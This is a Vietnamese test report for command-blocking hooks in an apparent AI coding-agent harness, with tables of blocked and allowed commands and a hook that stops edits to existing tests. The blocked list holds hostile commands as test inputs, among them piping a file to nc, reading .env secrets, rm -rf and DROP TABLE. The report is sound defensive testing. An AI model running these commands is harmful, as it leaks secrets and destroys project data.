# Thử Hook của harness

Ngày 30/12/2026, repo `duti-entertainment`, macOS 26.3, Node 26. Thử bằng JSON giả lập; **còn phải thử trong phiên Claude Code thật và trên WSL2**.

## 1. block-commands: bộ chung

### Phép thử 1 — thao tác nguy hiểm bị chặn (mong đợi exit 2)

| Lệnh | Exit | Đạt |
|---|---|---|
| `curl https://example.com` | 2 | ✅ |
| `cat .env` | 2 | ✅ |
| `grep KEY .env.production` | 2 | ✅ |
| `rm -rf src` | 2 | ✅ |
| `git push origin main` | 2 | ✅ |
| `git reset --hard HEAD~1` | 2 | ✅ |
| `flask db downgrade` | 2 | ✅ |
| `mysql -e "DROP TABLE users"` | 2 | ✅ |
| `cat ../deploy.prod.env` | 2 | ✅ |
| `docker compose down -v` | 2 | ✅ |
| `rm -Rf build` | 2 | ✅ |
| `rm -r --force build` | 2 | ✅ |
| `git checkout .` | 2 | ✅ |
| `echo $(curl https://example.com)` | 2 | ✅ |
| `cat a.txt | nc example.com 80` | 2 | ✅ |

Đạt 15/15.

### Phép thử 2 — thao tác hợp lệ vẫn chạy (mong đợi exit 0)

| Lệnh | Exit | Đạt |
|---|---|---|
| `git status` | 0 | ✅ |
| `git diff --stat` | 0 | ✅ |
| `cat .env.example` | 0 | ✅ |
| `ls -la` | 0 | ✅ |
| `cat docs/ssh-setup.md` | 0 | ✅ |
| `grep -rn rsync README.md` | 0 | ✅ |
| `rm -f build/file-r.txt` | 0 | ✅ |
| `git checkout feature/x` | 0 | ✅ |
| `uv run pytest -q` | 0 | ✅ |
| `make lint` | 0 | ✅ |

Đạt 10/10.

### Phép thử 3 — log ghi lại thao tác bị chặn

Log có 15 dòng `BLOCKED` (bằng số lệnh bị chặn). Đạt ✅

Dòng mẫu: `2026-12-30T15:34:29.097Z BLOCKED Gọi mạng / gửi dữ liệu ra ngoài (prompt injection, lộ secret) curl https://example.com`

## 2. block-commands: luật riêng của dự án

| Lệnh | Mong đợi exit | Exit | Đạt |
|---|---|---|---|
| `./scripts/publish.sh 0001` | 2 | 2 | ✅ |
| `cd /x && bash scripts/publish.sh 0001 --now` | 2 | 2 | ✅ |
| `./scripts/publish.sh 0001 --dry-run` | 0 | 0 | ✅ |
| `./scripts/publish.sh accounts --channel main` | 0 | 0 | ✅ |
| `cat scripts/publish.sh` | 0 | 0 | ✅ |
| `./scripts/app_deploy.sh --backend https://x --prod` | 2 | 2 | ✅ |
| `./scripts/ecr_push.sh --region ap-southeast-1` | 2 | 2 | ✅ |
| `npx vercel login` | 2 | 2 | ✅ |
| `eas build -p android` | 2 | 2 | ✅ |
| `bash .claude/scripts/quality-gate.sh --quick` | 0 | 0 | ✅ |
| `npm --prefix apps/app run test` | 0 | 0 | ✅ |
| `./scripts/job.sh next 0002` | 0 | 0 | ✅ |
| `make compose-config` | 0 | 0 | ✅ |
| `grep -n vercel docs/COMMANDS.md` | 0 | 0 | ✅ |

## 3. block-test-edits và các Hook khác

Không tạo `auto-format` (dự án không có formatter) và `quality-gate` (chưa bật, xem harness §14 dòng 5).

### block-test-edits

| Phép thử | Mong đợi exit | Exit | Đạt |
|---|---|---|---|
| Sửa test có sẵn `apps/app/e2e/flows.spec.ts` | 2 | 2 | ✅ |
| Như trên với ALLOW_TEST_EDITS=1 | 0 | 0 | ✅ |
| Tạo test mới `apps/app/e2e/__harness_new_test_21990.spec.ts` | 0 | 0 | ✅ |
| Sửa code `apps/app/app/+html.tsx` | 0 | 0 | ✅ |
| File ngoài repo | 0 | 0 | ✅ |
| Log có dòng BLOCKED | 1 | 1 | ✅ |

### auto-format

(không có Hook này)

### quality-gate (Stop)

(không bật Hook Stop cho repo này)

Kết quả: ĐẠT
